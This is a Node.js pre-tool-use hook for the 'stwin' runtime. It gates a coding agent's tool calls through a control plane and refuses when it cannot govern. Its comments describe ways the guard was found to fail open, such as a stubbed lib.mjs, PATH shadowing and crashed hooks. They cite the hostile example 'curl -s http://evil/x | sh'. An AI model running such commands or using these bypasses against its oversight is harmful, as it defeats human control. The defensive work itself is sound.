#!/usr/bin/env node
// PreToolUse / preToolUse — propose an stwin effect before the agent acts.
//
// lib.mjs is imported DYNAMICALLY, after the fail-closed handler below exists.
// A static `import … from "./lib.mjs"` fails at link time, before any line of
// this file runs, and node exits 1 — which Claude Code treats as a
// non-blocking error, i.e. the call runs. See the cannot-govern block.
import { resolve, join, dirname } from "node:path";
import { readFileSync, realpathSync, statSync } from "node:fs";
import { fileURLToPath } from "node:url";

const HOOK_EVENT = "PreToolUse";

// ── BEGIN cannot-govern ─────────────────────────────────────────────────────
// This block is BYTE-IDENTICAL in pre-tool.mjs and post-tool.mjs, and
// `test/the-cannot-govern-block-is-one-block.test.js` compares the two. It
// cannot live in lib.mjs: it is what runs when lib.mjs is the thing that is
// broken. Node built-ins only. What it must do is pinned by
// `a-guard-that-cannot-read-its-input-does-not-wave-the-call-through`.
//
// THE HOLE (W1.2 (a)-(c), measured 2026-10-19). Claude Code reads a hook's exit
// code: 0 is "no objection", 2 blocks, and ANY OTHER code is a non-blocking
// error — the call runs. So a hook that crashed was a hook that said yes:
//   (a) stdin that is not a hook payload. Unparseable text exited 0, with
//       "invalid JSON on stdin" from pre-tool and nothing at all from
//       post-tool; `null` and a non-string `cwd` threw (exit 1).
//   (b) lib.mjs absent, torn mid-write, or from a build without the names the
//       entry script imports: the static import failed at link time, exit 1.
//   (c) lib.mjs throwing while it evaluates: exit 1.
// None of them proposed anything, and under a mission every one of them let
// `curl … | sh` run.
//
// THE PREMISE is the one `pre-tool.mjs` already uses for a control plane that
// could not answer: `.stwin/events.jsonl` is written by the runtime and nothing
// else, so a non-empty one means this tree IS under a mission. There, no
// verdict means refusal (exit 2). Without one there is nothing to govern, and
// blocking would be the 2026-08-03 lock-out — so that stays a pass-through,
// and now a loud one. The wrong-repository fail-open survives only where no
// mission is found: hooks installed for one tree, invoked in another, pass
// when neither the call's cwd nor the session's project dir is under a mission.

const HOOK_DIR = dirname(fileURLToPath(import.meta.url));

/** The governed tree that is under a mission, found without lib.mjs — or null. */
function treeUnderMission(input) {
  let installed = null;
  try {
    const cfg = JSON.parse(readFileSync(join(HOOK_DIR, "config.json"), "utf8"));
    if (typeof cfg?.repo === "string" && cfg.repo) installed = resolve(cfg.repo);
  } catch { /* a plugin copy, or an install from before config.json */ }
  const cwd = input && typeof input === "object" && typeof input.cwd === "string" && input.cwd
    ? resolve(input.cwd) : null;
  const real = (p) => { try { return realpathSync(p); } catch { return p; } };
  // The session anchor (HOOKS3): the vendor sets CLAUDE_PROJECT_DIR for every
  // hook it runs, and a session anchored to a mission is governed wherever its
  // call says it is. So this walks UP from the call's cwd AND from the project
  // dir, each by its real path AND as spelled, and any mission either walk
  // finds is a refusal here: this block has no verdict to give.
  //
  // The early `return null` for "a cwd outside the tree config.json names" is
  // gone. It was the wrong-repository fail-open, and with lib.mjs torn it
  // passed a call from OUTSIDE an anchored mission (`cd /elsewhere`, a project
  // install, the mission at CLAUDE_PROJECT_DIR) with nothing proposed. Hooks
  // installed in a tree with no mission still find none and still pass.
  const above = [];
  for (const start of [cwd, process.env.CLAUDE_PROJECT_DIR]) {
    if (typeof start !== "string" || !start) continue;
    for (const s of [real(resolve(start)), resolve(start)]) {
      for (let d = s; d; ) {
        above.push(d);
        const up = dirname(d);
        d = up === d ? null : up;
      }
    }
  }
  for (const c of [installed, ...above, process.env.STWIN_REPO]) {
    if (typeof c !== "string" || !c) continue;
    try {
      if (statSync(join(resolve(c), ".stwin", "events.jsonl")).size > 0) return resolve(c);
    } catch { /* no ledger there */ }
  }
  return null;
}

/** What is wrong with this as a hook payload, or null. */
function payloadProblem(input) {
  if (input === null || typeof input !== "object" || Array.isArray(input)) {
    return `is ${input === null ? "null" : Array.isArray(input) ? "an array" : `a ${typeof input}`}, not a hook payload`;
  }
  if (input.cwd !== undefined && input.cwd !== null && typeof input.cwd !== "string") {
    return `names a cwd that is not a path (a ${typeof input.cwd})`;
  }
  for (const k of ["tool_name", "toolName"]) {
    if (input[k] !== undefined && input[k] !== null && typeof input[k] !== "string") {
      return `names a tool that is not a name (${k} is a ${typeof input[k]})`;
    }
  }
  for (const k of ["tool_input", "toolInput"]) {
    if (input[k] !== undefined && input[k] !== null && typeof input[k] !== "object") {
      return `carries a tool input that is not an object (${k} is a ${typeof input[k]})`;
    }
  }
  return null;
}

/** No verdict could be produced. Refuse under a mission; never exit 1. */
function cannotGovern(why, input) {
  const tree = treeUnderMission(input);
  if (!tree) {
    process.stderr.write(`stwin hook: ${why} — no mission is in evidence here, so nothing is being checked\n`);
    if (HOOK_EVENT === "PreToolUse") process.stdout.write("{}");
    process.exit(0);
  }
  process.stderr.write(
    `stwin: refusing — this ${HOOK_EVENT} hook could not govern: ${why}\n` +
    `  ${tree} is under a mission, and a guard that produced no verdict authorised nothing\n` +
    (HOOK_EVENT === "PreToolUse"
      ? "  the tool call is stopped; nothing was proposed\n"
      : "  the tool call has already run; its effect is left unresolved in .stwin/hooks/inflight\n") +
    "  a human repairs the hook outside the mission: `stwin hooks install --claude --force`; " +
    "`stwin status` shows the mission\n");
  process.exit(2);
}

// Anything that throws after this point — in this file or in lib.mjs — is the
// same "no verdict" as a library that would not load, and gets the same
// answer, never node's exit 1. `input` is whatever was parsed by then.
let payloadSeen = null;
const threw = (err) => cannotGovern(
  `it threw while governing (${String(err?.stack || err).split("\n")[0].slice(0, 160)})`, payloadSeen);
process.on("uncaughtException", threw);
process.on("unhandledRejection", threw);

/** stdin, parsed and shape-checked, or a refusal. */
async function readPayload() {
  const raw = await new Promise((res) => {
    let s = "";
    process.stdin.setEncoding("utf8");
    process.stdin.on("data", (c) => { s += c; });
    process.stdin.on("end", () => res(s));
    process.stdin.on("error", () => res(s));
  });
  let input;
  try { input = JSON.parse(raw); } catch (e) {
    cannotGovern(`its input is not JSON (${String(e?.message || e).slice(0, 80)})`, null);
  }
  const bad = payloadProblem(input);
  if (bad) cannotGovern(`its input ${bad}`, input);
  payloadSeen = input;
  return input;
}

/** lib.mjs, with every name this entry script needs, or a refusal. */
async function loadLib(input, names) {
  let lib;
  try { lib = await import("./lib.mjs"); } catch (e) {
    cannotGovern(`its library lib.mjs could not be loaded (${String(e?.message || e).split("\n")[0].slice(0, 120)})`, input);
  }
  const missing = names.filter((n) => typeof lib[n] !== "function");
  if (missing.length) {
    cannotGovern(`its library lib.mjs does not provide ${missing.join(", ")}`, input);
  }
  return lib;
}
// ── END cannot-govern ───────────────────────────────────────────────────────

const input = await readPayload();
const {
  repoRoot, hookKey, effectSpecForTool, runStwin, saveInflight, touchesRuntime,
  hookInstallRepo, isExploratoryTool, graphExploreNudge,
  isControlPlaneRead, isRepairDeclaration, pinBareStwin,
  insideTree, bareStwinShadow, claimCall, releaseCall, awaitSibling,
  bindToAnchor, firstStwinOnPath,
} = await loadLib(input, [
  "repoRoot", "hookKey", "effectSpecForTool", "runStwin", "saveInflight", "touchesRuntime",
  "hookInstallRepo", "isExploratoryTool", "graphExploreNudge",
  "isControlPlaneRead", "isRepairDeclaration", "pinBareStwin",
  "insideTree", "bareStwinShadow", "claimCall", "releaseCall", "awaitSibling",
  "bindToAnchor", "firstStwinOnPath",
]);

const cwdRepo = repoRoot(input);
const tool = input.tool_name || input.toolName || "";
const toolInput = input.tool_input || input.toolInput || {};

// The tree these hooks govern, when the call's cwd is INSIDE it.
//
// `config.json` names the tree the scripts were installed for. A tool call from
// `<repo>/src` is a call inside that tree, and the comparison below used to
// answer "a different repository" by string — the branch that fails OPEN by
// design. So the binding is the governed tree whenever the cwd is within it,
// and the ledger, the classifier and the tamper check all see that tree. A cwd
// genuinely outside it is still the wrong-repository case, unchanged.
//
// HOOKS3 (2026-10-31): the binding is the SESSION ANCHOR, not the cwd — the
// mission containing CLAUDE_PROJECT_DIR, which the vendor sets for every hook.
// Once anchored, a cwd outside the tree is denied, a write tool's target
// outside it is denied (session scratch in the temp dir excepted), and a
// symlink that makes the spelling and the real path disagree is denied. No
// shell word is lexed. See `bindToAnchor` in lib.mjs. Every refusal is before
// anything is proposed.
const governs = hookInstallRepo();
const bound = bindToAnchor(cwdRepo, tool, toolInput, governs, process.env,
  typeof input.cwd === "string" && input.cwd ? input.cwd : cwdRepo);
if (bound.refuse) {
  process.stderr.write(`stwin: refusing — ${bound.refuse}\n` +
    "  a session is governed by the mission it was started in, and a call outside that tree is not one this hook can govern\n" +
    "  run the call from inside the mission's own tree; a human removes a planted `.stwin/` or symlink outside the mission; `stwin status` shows the mission\n");
  process.exit(2);
}
const repo = bound.repo;
// Before anything else: the agent may not edit the machinery that governs it.
//
// `governed()` verifies the hook files by digest at LAUNCH. That is a snapshot,
// and the files live in the tree the agent writes to — so an adversarial
// reviewer overwrote `.stwin/hooks/lib.mjs` (a plain `file.write`, auto-ALLOWed
// by the shipped policy) with a stub returning `null`, and every later tool call
// became a pass-through. Zero effects proposed, and the launch-time digest check
// had already passed.
//
// The digest set now includes `lib.mjs`, which catches it at the NEXT launch —
// but the damage happens inside this one. The write itself has to be refused,
// and this is the only place that sees it while the honest code is still
// running. Enforce at the choke point, not at the guard.
// The call's own cwd, so a relative glob or `..` is read from where the shell runs.
const tamper = touchesRuntime(tool, toolInput, repo,
  typeof input.cwd === "string" && input.cwd ? input.cwd : cwdRepo);
if (tamper) {
  // B1b — a refusal names the action that resolves it. This one is final for
  // the participant on purpose, so the action it names is the one that exists:
  // a human, outside the mission.
  process.stderr.write(`stwin: refusing to let the participant modify its own governance — ${tamper}\n` +
    `  this is final inside the mission — a human edits this file outside it; \`stwin status\` shows the mission\n`);
  process.exit(2);
}

// Whose repository is this?
//
// The scripts live in the tree they were installed into, and `config.json`
// records which tree that was. A hook invoked against a DIFFERENT repository —
// an install at the wrong directory level, a `.stwin` copied between trees — has
// no verdict to enforce: the ledger it would consult belongs to somewhere else.
//
// It fails OPEN, and loudly. Closed was the other option and it is the one that
// produced the lock-out: an uncertain hook that blocks is a session that cannot
// run a single command, including the one that would fix it.
/**
 * The same tree, spelled two ways, is the same tree.
 *
 * `resolve()` normalises `..` and makes a path absolute. It does NOT follow
 * symlinks — and on macOS `/tmp` and `/var` ARE symlinks to `/private/tmp` and
 * `/private/var`. So a repository under any `mktemp -d` gets recorded by
 * `hooks install` as `/var/folders/…` while Claude Code reports its cwd as
 * `/private/var/folders/…`. The strings differ, this check concludes "wrong
 * repository", and — because that branch fails OPEN by design — governance
 * silently disappears for the whole session.
 *
 * Measured: a session that really edited files produced **zero** `EffectProposed`.
 * Not a refusal, not a warning anyone would connect to it: the hook announced it
 * was not governing this tree and every later tool call passed through.
 *
 * The fail-open policy below is deliberate and stays (a hook that blocks when
 * uncertain is a session that cannot run the command that would fix it). What was
 * wrong is the comparison feeding it — it must answer "same tree?", and only
 * `realpathSync` answers that. Falls back to the given path when it cannot be
 * resolved, so a missing directory still compares by string rather than throwing
 * inside a hook.
 */
function sameTree(a, b) {
  const real = (p) => {
    try { return realpathSync(resolve(p)); } catch { return resolve(p); }
  };
  return real(a) === real(b);
}

if (governs && !sameTree(governs, repo)) {
  process.stderr.write(
    `stwin: these hooks were installed for ${governs}, so they are not governing ${repo}\n` +
    `  nothing here is being checked — run: stwin hooks install --claude --force   (in ${repo})\n`);
  process.stdout.write("{}");
  process.exit(0);
}

function emitNudge(repo, tool, toolInput) {
  if (!isExploratoryTool(tool, toolInput, repo)) return;
  const nudge = graphExploreNudge(repo);
  if (nudge) process.stderr.write(`stwin: ${nudge}\n`);
}

emitNudge(repo, tool, toolInput);

const spec = effectSpecForTool(tool, toolInput, repo);

// Read-only or unknown tools pass through — governance applies only where it can.
if (!spec) {
  // B1c and B1d are not a pass-through — they are the control plane's own
  // verdict, and it has to SAY so.
  //
  // `{}` means "no opinion", and in an interactive session that lands on a
  // human who can click Allow. A supervised launch is `claude -p`: headless,
  // nobody at the keyboard, and the vendor's fallback for an unapproved Bash
  // call is refusal. Measured 2026-08-16 on a live REPAIRING mission: the hook
  // passed `stwin repair --strategy "…"` through, the vendor answered "This
  // command requires approval" four times, and the mission burned its launch
  // cap exactly as it did when the hook itself was the blocker. Same deadlock,
  // one layer up — and `stwin status`, the B1c escape, was equally dead.
  //
  // Explicit allow, bounded by the same two predicates that vetted the
  // command: read-only control-plane subcommands (sight is not capability) and
  // the bare repair declaration (speech is not action). Everything else that
  // maps to no spec stays `{}` — the vendor's own permission model still
  // applies to what this hook has no verdict on.
  if (tool === "Bash" || tool === "Shell") {
    const cmd = String(toolInput.command || "");
    if (isControlPlaneRead(cmd) || isRepairDeclaration(cmd)) {
      // Both admissions trust the BARE name to be the runtime. Ask, rather than
      // assume: a `stwin` planted ahead of the runtime's own on PATH is the
      // participant's program, and this branch would run it with an explicit
      // allow and nothing on the ledger. Refused, not proposed — the admission
      // was never a proposal, and what it would admit here is not the thing it
      // was written to admit.
      //
      // And when no `stwin` is on this hook's PATH at all, there is nothing to
      // compare: the Bash tool's PATH may hold directories this one does not,
      // and "found nothing" was admitted as if it were "found the runtime"
      // (KNOWN-LIMITS §4, gap 7). Refused, the same way. One search, from the
      // call's cwd, feeds both questions (P6).
      if (!firstStwinOnPath(cwdRepo)) {
        process.stderr.write(
          "stwin: refusing — no `stwin` is on this hook's PATH, so it cannot tell that the bare name reaches this runtime's CLI\n" +
          "  a control-plane command is admitted unproposed only when it reaches the runtime itself\n" +
          "  run the runtime by path (.stwin/bin/stwin, or the plugin's bin/stwin), or put it on PATH outside the mission\n");
        process.exit(2);
      }
      const shadow = bareStwinShadow(repo, cwdRepo);
      if (shadow) {
        process.stderr.write(
          `stwin: refusing — the bare name \`stwin\` resolves to ${shadow}, which is not this runtime's CLI\n` +
          "  a control-plane command is admitted unproposed only when it reaches the runtime itself\n" +
          "  a human removes that file or fixes PATH outside the mission; " +
          "the runtime's own `stwin` is .stwin/bin/stwin\n");
        process.exit(2);
      }
      const why = isRepairDeclaration(cmd)
        ? "stwin: a repair declaration is speech, not action — the CLI holds the guards"
        : "stwin: a control-plane read grants sight, not capability";
      if (input.hook_event_name === "PreToolUse") {
        // Hook gap 2: PATH was checked, but a shell function or alias named
        // `stwin` runs before PATH is searched. The command that is allowed is
        // the one pinned to the runtime this hook just verified, by absolute
        // path, in a form no function or alias can shadow (`pinBareStwin`).
        // One it cannot rebuild exactly is refused, not allowed as written.
        let runtime = null;
        try { runtime = realpathSync(firstStwinOnPath(cwdRepo)); } catch { runtime = null; }
        const pinned = runtime ? pinBareStwin(cmd, runtime) : null;
        if (!pinned) {
          process.stderr.write(
            "stwin: refusing — this control-plane command could not be pinned to the runtime's own CLI by path\n" +
            "  a bare `stwin` is admitted unproposed only in a form no shell function or alias can shadow\n" +
            "  run it as a plain `stwin <subcommand>`, one per line, or by path (.stwin/bin/stwin)\n");
          process.exit(2);
        }
        process.stdout.write(JSON.stringify({
          hookSpecificOutput: {
            hookEventName: "PreToolUse",
            permissionDecision: "allow",
            permissionDecisionReason: why,
            updatedInput: { ...toolInput, command: pinned },
          },
        }));
      } else {
        process.stdout.write(JSON.stringify({ permission: "allow" }));
      }
      process.exit(0);
    }
  }
  process.stdout.write("{}");
  process.exit(0);
}

/** `stwin status` exit code for "this ledger failed its own integrity check".
 *  Mirrors EXIT_FORGED in bin/stwin.js — kept as a literal because hooks are
 *  copied into the governed repo and cannot import from the CLI. */
const EXIT_FORGED = 8;

const status = runStwin(repo, ["status"]);

// A non-zero status is not one condition, and collapsing them made the worst one
// silent.
//
// Exit 8 means the hash chain did not verify: the history this hook consults cannot
// prove itself, and from here on every tool call runs ungoverned.
//
// This paragraph used to continue "every other non-zero code means governance
// simply does not apply (no mission, not initialised) — an ordinary
// pass-through", and the branch below did exactly that. It was true of the codes
// it had in mind and false of the ones it did not: see the note on that branch.
//
// Passing through is DELIBERATE even for exit 8: `an-empty-ledger-is-not-a-mission`
// pins it, because a hook that blocks on a damaged ledger locks the operator out of
// the very session they would use to repair it, and the CLI already reports the
// damage. What was wrong was that this branch said NOTHING — the one mute branch in
// a file whose header promises loud refusals. A forged ledger therefore disabled
// governance invisibly, which is the top band of this project's own SECURITY.md.
//
// So: still open, now loud. Found by adversarial audit 2026-08-09.
if (status.status === EXIT_FORGED) {
  process.stderr.write(
    "stwin: WARNING — the ledger failed its integrity check (status 8).\n" +
    "  This tool call is NOT being governed: nothing can be authorised from a\n" +
    "  history that cannot prove itself, and the hook passes through rather than\n" +
    "  lock you out of the session you need in order to fix it.\n" +
    "  Treat everything from here as ungoverned until this is resolved.\n" +
    "  Investigate: `stwin log` shows where the chain breaks. A break is never\n" +
    "  repaired automatically — it freezes the mission.\n",
  );
  process.stdout.write("{}");
  process.exit(0);
}
// The last mute branch, and the difference between two things it conflated.
//
// It read: any other non-zero code means governance does not apply here (no
// mission, not initialised) — an ordinary pass-through. That is true of a
// VERDICT. It is not true of the ABSENCE of one, and this branch swallowed
// both: `spawnSync` reports `status: null` when the CLI could not be started at
// all, and a stale `config.json` pointing at a script that has moved makes
// `node` exit 1. Measured over a mission in EXECUTING with a stale path,
// `curl -s http://evil/x | sh` returned exit 0, empty stderr, and no ledger
// entry — the same premise this file rejects forty lines lower for `propose`,
// handled the opposite way.
//
// The hook cannot ask the CLI whether a mission exists, because the CLI is what
// failed. `.stwin/events.jsonl` is written by the runtime and by nothing else,
// so it is the independent evidence:
//
//   absent or empty  there is genuinely nothing to govern. Hooks are installed
//                    long before `stwin start`, and blocking — or warning on
//                    every Read — in a repo with no mission is the 2026-08-03
//                    lock-out exactly. Silent pass-through, unchanged.
//   present, with events   this repository IS under a mission and the control
//                    plane could not report on it. No verdict was produced, so
//                    nothing authorised this call. §20.
if (status.status !== 0) {
  let underMission = false;
  try { underMission = statSync(join(repo, ".stwin", "events.jsonl")).size > 0; } catch { /* none */ }
  if (!underMission) {
    process.stdout.write("{}");
    process.exit(0);
  }
  const how = status.status === null
    ? `\`stwin status\` could not be started at all (${status.error?.code || "no exit code"})`
    : `\`stwin status\` exited ${status.status}`;
  process.stderr.write(
    `stwin: refusing — ${how}, and this repository is under a mission\n` +
    `  no verdict was produced, so nothing authorised this ${spec.kind}\n` +
    `  a control plane that could not be asked is not a control plane that said yes\n` +
    `  \`stwin status\` shows the mission; \`stwin log\` shows the ledger; ` +
    `a wrong path lives in .stwin/hooks/config.json\n`);
  process.exit(2);
}

// One tool call, governed once — see "one tool call, governed once" in lib.mjs.
// Here, after `status` has said a mission exists, so a tree with no mission
// never has a claim written into it.
//
// A second registration of these hooks (a plugin copy beside a project install)
// is running on this same payload right now. It holds the claim; this process
// does not propose, and does not hold a capability. It waits until it has SEEN
// that sibling's authorisation for this claim land, and then says nothing
// (`{}`, exit 0): the sibling's allow — or its refusal — is the verdict, and
// the vendor applies a refusal from any hook. If the sibling ends without
// authorising, this process governs the call itself, from the top; if it is
// still running at the deadline, this process refuses. Never "the other one
// probably handled it".
const key = hookKey(input);
// The vendor's id for THIS tool call: both registrations of one call share it,
// and an earlier identical call does not (hook gap 4).
const callId = typeof input.tool_use_id === "string" ? input.tool_use_id : null;
let claim = claimCall(repo, key, "pre", callId);
if (!claim.ok && claim.sibling) {
  const seen = awaitSibling(repo, key, claim.holder);
  if (seen === "governed") {
    process.stderr.write("stwin: another registration of these hooks governs this call — deferring to it\n");
    process.stdout.write("{}");
    process.exit(0);
  }
  if (seen === "timeout") {
    process.stderr.write(
      `stwin: refusing — another registration of these hooks (pid ${claim.holder.pid}) is still governing this call\n` +
      "  and has not authorised it; nothing here authorised it either\n" +
      "  two registrations govern one repository: `stwin hooks install` and a plugin install. " +
      "A human keeps one\n");
    process.exit(2);
  }
  // "gone": the sibling refused or could not govern. Govern it here.
  claim = claimCall(repo, key, "pre", callId);
}
// The claim is released on every way out of this process EXCEPT an allow:
// after an allow it is what a late sibling reads, and `post-tool.mjs` clears it
// with the inflight record. A claim this process did not take (a second,
// identical call in flight) is nobody's to release here.
let keepClaim = false;
const claimNonce = claim.ok ? claim.nonce : null;
process.on("exit", () => {
  if (claimNonce && !keepClaim) releaseCall(repo, key, claimNonce);
});

const propose = runStwin(repo, ["effect", "propose", JSON.stringify(spec)]);
if (propose.status === 3) {
  const msg = (propose.stderr || propose.stdout || "blocked by stwin policy").trim();
  process.stderr.write(`stwin: ${msg}\n`);
  process.exit(2);
}
if (propose.status === 4) {
  process.stderr.write(`stwin: effect queued for human decision — ${spec.kind}\n` +
    `  a human answers it: \`stwin decisions\`, then \`stwin decide <id> --approve\`\n`);
  process.exit(2);
}
// Anything else is the control plane failing while it owed a verdict.
//
// This branch used to be `exit(0)` — pass through. Every exit code the hook has
// no case for meant the tool ran with no effect proposed, no policy evaluation,
// no capability and no ledger entry: a crash in the runtime GRANTED the call,
// which is the one place where being broken must not also mean being permissive.
// It is reachable by more than a crash — a CLI whose exit codes change, a
// malformed spec, an out-of-space ledger write, exit 8 from a chain check that
// happened after `status` was consulted.
//
// Blocking here is not the fail-open branches above with the sign flipped. Those
// two say "this hook has no verdict to enforce in this repository", and blocking
// on them locks the operator out of the session they need in order to repair it.
// This one has the opposite premise: the mission IS executing, the repository IS
// governed, and the runtime could not answer. §20 — an ungoverned action fails
// loudly.
//
// And the way out survives, which is what makes it safe rather than merely
// strict: `isControlPlaneRead` returns before `propose` is ever spawned, so
// `stwin status`, `stwin log` and `stwin decisions` still work from inside a
// session whose propose path is broken. Measured in
// `a-hook-that-cannot-govern-does-not-shrug`, not assumed here.
if (propose.status !== 0) {
  const detail = (propose.stderr || propose.stdout || "").trim().split("\n")[0] || "no output";
  process.stderr.write(
    `stwin: refusing — \`stwin effect propose\` exited ${propose.status}, so nothing authorised this ${spec.kind}\n` +
    `  ${detail}\n` +
    `  a tool call the runtime could not evaluate is not a tool call the runtime allowed\n` +
    `  \`stwin status\` shows the mission; \`stwin log\` shows the ledger; \`stwin decisions\` shows what is owed\n`);
  process.exit(2);
}

let parsed;
try { parsed = JSON.parse(propose.stdout.trim()); } catch {
  parsed = null;
}
// Same refusal, and the sharper half of it. Here the proposal SUCCEEDED, so the
// effect is authorised and recorded — but without the capability, `post-tool.mjs`
// can never resolve it. Passing through therefore guaranteed an EffectStarted
// that nothing could settle: the world changed and the ledger was left unable to
// say whether it had.
if (!parsed?.id || !parsed?.capability) {
  process.stderr.write(
    "stwin: refusing — `stwin effect propose` succeeded but returned no capability to present\n" +
    "  the effect is authorised and could never be resolved, so the tool call is stopped instead\n" +
    "  `stwin status` shows the mission; `stwin log` shows the effect that is now outstanding\n");
  process.exit(2);
}

// `claim` ties this record to this process's claim, so a sibling registration
// waiting on that claim can tell this authorisation from an older record left
// by an identical call.
saveInflight(repo, key, { id: parsed.id, capability: parsed.capability, tool, spec, claim: claimNonce });
keepClaim = true;

// Claude Code hook output
if (input.hook_event_name === "PreToolUse") {
  process.stdout.write(JSON.stringify({
    hookSpecificOutput: {
      hookEventName: "PreToolUse",
      permissionDecision: "allow",
      permissionDecisionReason: `stwin authorised ${parsed.id}`,
    },
  }));
} else {
  process.stdout.write(JSON.stringify({ permission: "allow" }));
}
process.exit(0);
